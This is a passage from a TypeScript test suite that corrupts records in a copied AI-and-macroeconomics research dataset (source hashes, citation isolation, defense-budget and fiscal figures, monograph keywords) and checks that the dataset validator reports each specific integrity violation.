      const defPath = join(tmp, 'data', 'geopolitics', 'defense-budgets.jsonl')
      const defRows = readFileSync(defPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedDef = defRows.map((row) =>
        row.record_id === 'def-cn-2026'
          ? { ...row, military_spend_usd_b: 340.0, ai_autonomy_defense_budget_usd_b: 12.0 }
          : row
      )
      writeFileSync(defPath, `${mutatedDef.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedSrc = srcRows.map((row) => {
        if (row.source_id === 'src-p704-wiki-smic') {
          const synth = createHash('sha256')
            .update(
              JSON.stringify({
                canonical_url: row.canonical_url,
                source_kind: row.source_kind,
                title: row.title,
                authors_or_org: row.authors_or_org,
                published_at: row.published_at
              })
            )
            .digest('hex')
          return { ...row, content_sha256: synth }
        }
        return row
      })
      writeFileSync(srcPath, `${mutatedSrc.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findRows.map((r) =>
        r.step_id === 'P7.04'
          ? {
              ...r,
              source_ids: ['src-p704-uscc-2026-ch8-silicon-sovereignty', 'src-p703-sipri-milex-v1-2-xlsx']
            }
          : r
      )
      writeFileSync(findPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ba china_parallel_status lock violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ba china_gap_vs_frontier ordering violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ba china_parallel_source_ids isolation violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4ba def-cn-2026 honest-null lock violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4ba src-p704-* zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ba Paper X P7.04 source isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.05: Pass 4bb hard-fails on PWT >2023 splice, FDA 2025 NDA+BLA mismatch, null cd_index_basis, USGS >100% share, non-src-p705 USGS citation, and non-src-p705 finding citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p705-p4bb-'))
    try {
      copyRepoToTmp(tmp)
      const metaPath = join(tmp, 'data', 'history', 'metascience-tfp.jsonl')
      const metaRows = readFileSync(metaPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedMeta = metaRows
        .filter((row) => row.country_iso2 !== 'TW')
        .map((row) => {
          if (row.record_id === 'meta-us-2024') {
            return { ...row, tfp_index: 1.005, tfp_basis: 'pwt_11_0_rtfpna_2021_1' }
          }
          if (row.record_id === 'meta-us-2025') {
            return { ...row, fda_cder_nda_approvals: 30, fda_cder_bla_approvals: 12 }
          }
          if (row.record_id === 'meta-us-2010') {
            return { ...row, cd_index_basis: null }
          }
          return row
        })
      writeFileSync(metaPath, `${mutatedMeta.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const spofPath = join(tmp, 'data', 'geopolitics', 'supply-chokepoints.yaml')
      const spofRaw = readFileSync(spofPath, 'utf-8')
      const mutatedSpof = spofRaw
        .replace('usgs_mine_top_share_pct: 23.03', 'usgs_mine_top_share_pct: 101.2')
        .replace('    - src-p705-usgs-mcs2026-t4-export-ctrl', '    - src-p704-uscc-2025-ch6-innovation-flywheels')
      writeFileSync(spofPath, mutatedSpof, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findRows.map((r) =>
        r.step_id === 'P7.05'
          ? {
              ...r,
              source_ids: ['src-p705-pwt-11-0-xlsx', 'src-p704-uscc-2026-ch8-silicon-sovereignty'],
              falsification_trigger: ' '.repeat(20)
            }
          : r
      )
      writeFileSync(findPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb missing required entity "TW"'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb PWT 11.0 zero-splice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb FDA NDA+BLA parity violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb CD-index basis violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb usgs_mineral_source_ids isolation violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb Paper X P7.05 source isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bb Paper X P7.05 hygiene violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.06: Pass 4bc hard-fails on src-p706 duplicate URL / synthetic SHA-256', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p706-p4bc-src-'))
    try {
      copyRepoToTmp(tmp)
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const rows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutated = rows.map((row) => {
        if (row.source_id === 'src-p706-oa-blanchard-2019-public-debt') {
          const synth = createHash('sha256')
            .update(
              JSON.stringify({
                canonical_url: row.canonical_url,
                source_kind: row.source_kind,
                title: row.title,
                authors_or_org: row.authors_or_org,
                published_at: row.published_at
              })
            )
            .digest('hex')
          return { ...row, content_sha256: synth }
        }
        if (row.source_id === 'src-p706-oa-ruttan-2006-war-economic-growth') {
          return { ...row, canonical_url: 'https://api.openalex.org/works/W2918799501' }
        }
        return row
      })
      writeFileSync(srcPath, `${mutated.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bc src-p706-* zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bc src-p706-* duplicate URL violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.06: Pass 4bc hard-fails on unreferenced src-p706-* source row', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p706-p4bc-unref-'))
    try {
      copyRepoToTmp(tmp)
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const rows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutated = rows.map((r) => {
        if (r.step_id === 'P7.06' && Array.isArray(r.source_ids)) {
          return {
            ...r,
            source_ids: r.source_ids.filter((s) => s !== 'src-p706-oa-kondratiev-1935-long-waves')
          }
        }
        return r
      })
      writeFileSync(findPath, `${mutated.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bc zero-unreferenced src-p706-* linkage violation'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.06: Pass 4bc hard-fails on non-src-p706-* bleed and fewer than 3 rings in P7.06 finding', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p706-p4bc-find-'))
    try {
      copyRepoToTmp(tmp)
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const rows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutated = rows.map((r) =>
        r.step_id === 'P7.06'
          ? {
              ...r,
              rings: ['3', '2'],
              source_ids: ['src-p706-oa-blanchard-2019-public-debt', 'src-p705-pwt-11-0-xlsx']
            }
          : r
      )
      writeFileSync(findPath, `${mutated.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bc Paper X P7.06 source isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bc Paper X P7.06 multi-ring violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.06: Pass 4bc hard-fails on missing monograph or local file:/// URI', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p706-p4bc-mono-'))
    try {
      copyRepoToTmp(tmp)
      const monoPath = join(tmp, 'content', 'macro', 'long-duree-geopolitics-and-metascience.md')
      rmSync(monoPath, { force: true })
      const repMissing = validateDataset(tmp)
      expect(repMissing.ok).toBe(false)
      expect(repMissing.errors.some((e) => e.message.includes('Pass 4bc monograph lock violation: missing'))).toBe(true)

      const monoContent = `${'Kondratiev Perez Sovereign Defense Floor Taiwan China Apprenticeship Cliff Metascience Steelmanned Falsification '.repeat(60)}file:///Users/alice/test.md`
      writeFileSync(monoPath, monoContent, 'utf-8')
      const repUri = validateDataset(tmp)
      expect(repUri.ok).toBe(false)
      expect(repUri.errors.some((e) => e.message.includes('Pass 4bc monograph portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.06: Pass 4bc hard-fails on monograph missing required pillar keyword', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p706-p4bc-kw-'))
    try {
      copyRepoToTmp(tmp)
      const monoPath = join(tmp, 'content', 'macro', 'long-duree-geopolitics-and-metascience.md')
      const stripped = readFileSync(monoPath, 'utf-8')
        .replaceAll('Apprenticeship Cliff', 'Entry Hiring Shift')
        .replaceAll('Falsification', 'Testing Note')
      writeFileSync(monoPath, stripped, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bc monograph 6-pillar coverage violation: missing required keyword "Apprenticeship Cliff"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bc monograph 6-pillar coverage violation: missing required keyword "Falsification"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.06: Pass 4bc hard-fails on Ring 3A foundation continuity breach', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p706-p4bc-cont-'))
    try {
      copyRepoToTmp(tmp)
      const spofPath = join(tmp, 'data', 'geopolitics', 'supply-chokepoints.yaml')
      const mutatedSpof = readFileSync(spofPath, 'utf-8').replace(
        /china_parallel_status: [a-z_]+/,
        'china_parallel_status: null'
      )
      writeFileSync(spofPath, mutatedSpof, 'utf-8')
      const lwPath = join(tmp, 'data', 'history', 'long-waves.yaml')
      const lwLines = readFileSync(lwPath, 'utf-8').split('\n')
      const cutIdx = lwLines.findIndex((l) => l.includes('wave-6-ai-biotech-energy'))
      if (cutIdx > 0) {
        writeFileSync(lwPath, `${lwLines.slice(0, cutIdx - 1).join('\n')}\n`, 'utf-8')
      }
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bc Ring 3A continuity violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 Wave 2: Passes 4ax and 4bc reject metadata_only regression and non-permissive full_markdown_snapshot', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p7w2-mode-lock-'))
    try {
      copyRepoToTmp(tmp)
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const rows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const base = {
        source_kind: 'policy_doc',
        title: 'Synthetic Storage-Mode Regression Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        wayback_url: null,
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      const extras = [
        {
          ...base,
          source_id: 'src-p701-neg-metadata-only-regression',
          canonical_url: 'https://example.org/p701-metadata-only-regression',
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only'
        },
        {
          ...base,
          source_id: 'src-p701-neg-nonpermissive-snapshot',
          canonical_url: 'https://example.org/p701-nonpermissive-snapshot',
          license_spdx: 'All-Rights-Reserved-Metadata-Only',
          storage_mode: 'full_markdown_snapshot'
        },
        {
          ...base,
          source_id: 'src-p706-neg-metadata-only-regression',
          canonical_url: 'https://example.org/p706-metadata-only-regression',
          license_spdx: 'All-Rights-Reserved-Metadata-Only',
          storage_mode: 'metadata_only'
        },
        {
          ...base,
          source_id: 'src-p706-neg-nonpermissive-snapshot',
          canonical_url: 'https://example.org/p706-nonpermissive-snapshot',
          license_spdx: 'All-Rights-Reserved-Metadata-Only',
          storage_mode: 'full_markdown_snapshot'
        }
      ]
      writeFileSync(srcPath, `${[...rows, ...extras].map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      for (const [sid, passPrefix] of [
        ['src-p701-neg-metadata-only-regression', 'Pass 4ax src-p701-* provenance violation'],
        ['src-p706-neg-metadata-only-regression', 'Pass 4bc src-p706-* provenance violation']
      ] as const) {
        expect(
          rep.errors.some(
            (e) =>
              e.location.includes(sid) &&
              e.message.includes(passPrefix) &&
              e.message.includes('storage_mode must be "structured_digest_only" or permissive "full_markdown_snapshot"')
          ),
          `expected ${passPrefix} for ${sid}`
        ).toBe(true)
      }
      for (const lineNum of [rows.length + 2, rows.length + 4]) {
        expect(
          rep.errors.some(
            (e) =>
              e.pass === 'schema' &&
              e.location.endsWith(`sources.jsonl:${lineNum}`) &&
              e.message.includes('storage_mode "full_markdown_snapshot" requires a permissive SPDX license')
          ),
          `expected Pass 1 schema rejection for non-permissive snapshot on sources.jsonl:${lineNum}`
        ).toBe(true)
      }
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 Wave 2: all src-p7w1-* rows pass local artifact, URL, and SHA-256 provenance hygiene', () => {
    const srcPath = join(REPO_ROOT, 'data', 'observations', 'sources.jsonl')
    const rows = readFileSync(srcPath, 'utf-8')
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l) as Record<string, unknown>)

    const urlCounts = new Map<string, number>()
    for (const row of rows) {
      const url = typeof row.canonical_url === 'string' ? row.canonical_url : ''
      if (url) urlCounts.set(url, (urlCounts.get(url) ?? 0) + 1)
    }

    const p7w1Rows = rows.filter((r) => typeof r.source_id === 'string' && r.source_id.startsWith('src-p7w1-'))
    expect(p7w1Rows.length).toBe(8)
    for (const row of p7w1Rows) {
      const sid = String(row.source_id)
      const url = String(row.canonical_url ?? '')
      expect(
        ['structured_digest_only', 'full_markdown_snapshot'].includes(String(row.storage_mode)),
        `${sid} storage_mode`
      ).toBe(true)
      expect(typeof row.local_path === 'string' && row.local_path.length > 0, `${sid} local_path`).toBe(true)
      expect(existsSync(join(REPO_ROOT, String(row.local_path))), `${sid} local file missing`).toBe(true)
      expect(new URL(url).pathname).not.toBe('/')
      expect(urlCounts.get(url), `${sid} duplicate URL`).toBe(1)
      if (typeof row.content_sha256 === 'string') {
        expect(/^[a-f0-9]{64}$/.test(row.content_sha256), `${sid} SHA hex`).toBe(true)
        expect(/^([a-f0-9])\1{63}$/.test(row.content_sha256), `${sid} repeated SHA`).toBe(false)
        const syntheticHash = createHash('sha256')
          .update(
            JSON.stringify({
              canonical_url: row.canonical_url,
              source_kind: row.source_kind,
              title: row.title,
              authors_or_org: row.authors_or_org,
              published_at: row.published_at
            })
          )
          .digest('hex')
        expect(row.content_sha256).not.toBe(syntheticHash)
      }
    }
  })

  test('Pass 4bd (Phase 7 W4): hard-fails on wave-6 premature turn, milestone key_figures bleed, Reserved CN 2026 in P7.03, missing open-card link, blocker ring-2 src-p7 bleed, weak mechanism coupling, src-p7w1 synthetic SHA/metadata_only, and non-whitelisted null SHA/citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p7w4-p4bd-'))
    try {
      copyRepoToTmp(tmp)

      // Guard 1: wave-6 premature turning_point_year + Ring 3A milestone key_figures bleed
      const lwPath = join(tmp, 'data', 'history', 'long-waves.yaml')
      writeFileSync(
        lwPath,
        readFileSync(lwPath, 'utf-8').replace(
          /id: wave-6-ai-biotech-energy([\s\S]*?)turning_point_year: null/,
          'id: wave-6-ai-biotech-energy$1turning_point_year: 2028'
        ),
        'utf-8'
      )
      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const msRows = readFileSync(msPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedMs = msRows.map((r) =>
        r.event_id === 'ms-2024-05-china-big-fund-iii-344b-cny' ? { ...r, linked_entity_ids: ['sam-altman'] } : r
      )
      writeFileSync(msPath, `${mutatedMs.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 2: Reserved CN 2026 in P7.03 + missing open-card link in macro README
      const p703Path = join(tmp, 'content', 'macro', 'sovereign-defense-floor-1949-2026.md')
      writeFileSync(p703Path, `${readFileSync(p703Path, 'utf-8')}\n| *(Reserved)* | CN 2026 |\n`, 'utf-8')
      const readmePath = join(tmp, 'content', 'macro', 'README.md')
      writeFileSync(
        readmePath,
        readFileSync(readmePath, 'utf-8').replaceAll('../sources/open-cards/p704-github-qwen3.md', './gone-card.md'),
        'utf-8'
      )

      // Guard 3: src-p7* bleed onto ring:"2" blocker + mechanism src-p7* below floor 5
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkRaw = readFileSync(blkPath, 'utf-8')
      const ring2Match = blkRaw.match(/- id: (blk\/[^\n]+)\n(?:(?!- id:)[\s\S])*?ring: ['"]2['"]/)
      expect(ring2Match).not.toBeNull()
      const ring2Id = ring2Match?.[1] ?? ''
      writeFileSync(
        blkPath,
        blkRaw.replace(
          new RegExp(`(- id: ${ring2Id.replace('/', '\\/')}[\\s\\S]*?source_ids:\\n)`),
          '$1    - src-p701-imf-weo-oct2026\n'
        ),
        'utf-8'
      )
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      writeFileSync(
        mechPath,
        readFileSync(mechPath, 'utf-8').replace('    - src-p705-bls-tfp-historical-xlsx\n', ''),
        'utf-8'
      )

      // Guard 4 & 5: src-p7w1-* synthetic SHA + metadata_only + non-whitelisted null SHA & paper citation
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedSrc = srcRows.map((row) => {
        if (row.source_id === 'src-p7w1-nces-digest-table-322-10') {
          const synth = createHash('sha256')
            .update(
              JSON.stringify({
                canonical_url: row.canonical_url,
                source_kind: row.source_kind,
                title: row.title,
                authors_or_org: row.authors_or_org,
                published_at: row.published_at
              })
            )
            .digest('hex')
          return { ...row, storage_mode: 'metadata_only', content_sha256: synth }
        }
        if (row.source_id === 'src-p701-fred-us-10y-gs10') {
          return { ...row, content_sha256: null }
        }
        if (row.source_id === 'src-p704-arxiv-2512-02556-deepseek-v3-2') {
          return { ...row, citation_count: null }
        }
        return row
      })
      writeFileSync(srcPath, `${mutatedSrc.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd long_waves right-censored violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd Ring 3A milestone cross-ring bleed violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd P7.03 parity violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd macro README open-card link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd blocker ring-isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bd mechanism coupling violation: "mech-deflation-capex-margin-squeeze"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd Phase 7 provenance violation: storage_mode'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bd Phase 7 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bd Phase 7 honest-null SHA violation: non-whitelisted source "src-p701-fred-us-10y-gs10"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bd Phase 7 honest-null citation violation: non-whitelisted paper "src-p704-arxiv-2512-02556-deepseek-v3-2"'
          )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 Wave 4: CITATION.cff matches Croissant 0.7.0-phase7 and active doc headers carry zero superseded Phase 6 banners', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const staleBanners = [
      '67,578',
      '67,579',
      '52/59',
      '0.6.0-phase6',
      '2,286',
      '`60` SQL views / `61` JSON exports',
      '`83` repo-wide'
    ]
    const headerDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/README.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/README.md',
      'content/robotics/comparative-labor-and-robot-density.md',
      'content/people/README.md'
    ]
    for (const relPath of headerDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 12).join('\n')
      for (const banner of staleBanners) {
        expect(header.includes(banner), `${relPath} header contains stale Phase 6 banner "${banner}"`).toBe(false)
      }
    }

    const p706 = readFileSync(join(REPO_ROOT, 'content/macro/long-duree-geopolitics-and-metascience.md'), 'utf-8')
    expect(p706.includes('ready for **Wave 4**')).toBe(false)
  })

  test('Phase 7 Red-Team R1 (D2/D3): P7.06 explicitly labels FY2025 vs TTM-2026 CapEx denominators and content/people/ live-snapshot lines stay synced to 0.11.0-phase11', () => {
    const p706 = readFileSync(join(REPO_ROOT, 'content/macro/long-duree-geopolitics-and-metascience.md'), 'utf-8')
    expect(p706).toContain('FY2025')
    expect(p706).toContain('$378.723B')
    expect(p706).toContain('TTM-2026')
    expect(p706).toContain('$678.06B')
    expect(p706).toContain('`EU` `0.32%`')
    expect(p706).toContain('`GB` `0.08%`')
    expect(p706).toContain('`IN` `0.03%`')

    const worldview = readFileSync(
      join(REPO_ROOT, 'content/people/worldview-evolution-and-revealed-preferences.md'),
      'utf-8'
    )
    expect(worldview.includes('67,579')).toBe(false)
    expect(worldview.includes('`60` SQL views / `61` JSON exports')).toBe(false)
    expect(worldview).toContain('87,105')
    expect(worldview).toContain('`86` SQL views / `87` JSON exports')

    const agency = readFileSync(join(REPO_ROOT, 'content/people/agency-vs-structure-synthesis.md'), 'utf-8')
    expect(agency.includes('`346` orgs · `2,286` sources')).toBe(false)
    expect(agency.includes('currently undergoing hostile red-team revalidation')).toBe(false)
    expect(agency).toContain('`586` orgs · `4,177` sources')
    expect(agency).toContain('0.12.0-phase12')
  })

  test('Pass 4bd (Phase 7 R2): hard-fails on missing SG 1999 WEO debt, IL 2026 FRED 10Y real yield, UA OECD tax, and SA WB WDI R&D', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p7r2-p4bd-'))
    try {
      copyRepoToTmp(tmp)

      const smPath = join(tmp, 'data', 'history', 'sovereign-macro.jsonl')
      const smRows = readFileSync(smPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedSm = smRows.map((r) => {
        if (r.record_id === 'sov-sg-1999') return { ...r, public_debt_pct_gdp: null, debt_source_tag: null }
        if (r.record_id === 'sov-il-2026') return { ...r, real_long_rate_pct: null, real_rate_basis: null }
        return r
      })
      writeFileSync(smPath, `${mutatedSm.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const dfPath = join(tmp, 'data', 'history', 'demographics-fiscal.jsonl')
      const dfRows = readFileSync(dfPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedDf = dfRows.map((r) =>
        r.country_iso2 === 'UA' ? { ...r, labor_payroll_tax_share_of_total_rev_pct: null, tax_to_gdp_pct: null } : r
      )
      writeFileSync(dfPath, `${mutatedDf.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const mtPath = join(tmp, 'data', 'history', 'metascience-tfp.jsonl')
      const mtRows = readFileSync(mtPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedMt = mtRows.map((r) => (r.country_iso2 === 'SA' ? { ...r, rd_spend_pct_gdp: null } : r))
      writeFileSync(mtPath, `${mutatedMt.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd R2 SG WEO debt violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bd R2 IL/PL FRED 10Y yield violation: "sov-il-2026"'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd Wave 1 OECD tax violation: "UA"'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bd R2 WB WDI metascience violation: "SA"'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 Red-Team R3 (D1-D5): locks PL 2025 headroom, 3/23 & 22/23 OECD + 9 absences, Finding #87 counts, --w1w4 anchor, and post-R2 doc counts', () => {
    const readJsonlRows = (relPath: string): Record<string, unknown>[] =>
      readFileSync(join(REPO_ROOT, relPath), 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)

    // D1: PL 2025 fiscal headroom matches sovereign-macro.jsonl formula (-3.67%) and cites IRLTLT01PLM156N
    const sovPl2025 = readJsonlRows('data/history/sovereign-macro.jsonl').find((r) => r.record_id === 'sov-pl-2025')
    expect(sovPl2025).toBeDefined()
    const debt = Number(sovPl2025?.public_debt_pct_gdp)
    const pb = Number(sovPl2025?.primary_balance_pct_gdp)
    const r = Number(sovPl2025?.real_long_rate_pct)
    const g = Number(sovPl2025?.real_gdp_growth_pct)
    const headroomPl2025 = pb - ((r - g) / (100 + g)) * debt
    expect(headroomPl2025.toFixed(2)).toBe('-3.67')

    const p703 = readFileSync(join(REPO_ROOT, 'content/macro/sovereign-defense-floor-1949-2026.md'), 'utf-8')
    const plLine = p703.split('\n').find((l) => l.startsWith('| `PL` | **4.50%** |')) ?? ''
    expect(plLine).toContain('**-3.67%**')
    expect(p703).toContain('IRLTLT01PLM156N')
    expect(p703).toContain('-3.67%')
    expect(p703).toContain('-3.83%')
    expect(p703.includes('headroom = null without spliced 10Y yield')).toBe(false)

    // D2: 23 sampled OECD members (3/23 narrow >= 60%, 22/23 narrow+VAT in [60,85]) and 9 zero-OECD-tax entities
    const demoRows = readJsonlRows('data/history/demographics-fiscal.jsonl')
    const latestOecd = new Map<string, Record<string, unknown>>()
    const entitiesWithTax = new Set<string>()
    const allDemoEntities = new Set<string>()
    for (const row of demoRows) {
      const iso = String(row.country_iso2)
      allDemoEntities.add(iso)
      if (row.tax_source_tag !== null && row.tax_source_tag !== undefined) {
        entitiesWithTax.add(iso)
      }
      if (
        row.tax_source_tag === 'oecd_rsoecd_v2_s13' &&
        iso !== 'OECD' &&
        typeof row.labor_payroll_tax_share_of_total_rev_pct === 'number'
      ) {
        const prev = latestOecd.get(iso)
        if (!prev || Number(row.year) > Number(prev.year)) {
          latestOecd.set(iso, row)
        }
      }
    }
    expect(latestOecd.size).toBe(23)
    const oecdValues = Array.from(latestOecd.values())
    const narrowGe60 = oecdValues.filter((row) => Number(row.labor_payroll_tax_share_of_total_rev_pct) >= 60).length
    const narrowPlusVatInBand = oecdValues.filter((row) => {
      const nv = Number(row.labor_payroll_tax_share_of_total_rev_pct) + Number(row.vat_share_pct ?? 0)
      return nv >= 60 && nv <= 85
    }).length
    expect(narrowGe60).toBe(3)
    expect(narrowPlusVatInBand).toBe(22)

    const zeroTaxEntities = Array.from(allDemoEntities)
      .filter((iso) => !entitiesWithTax.has(iso))
      .sort()
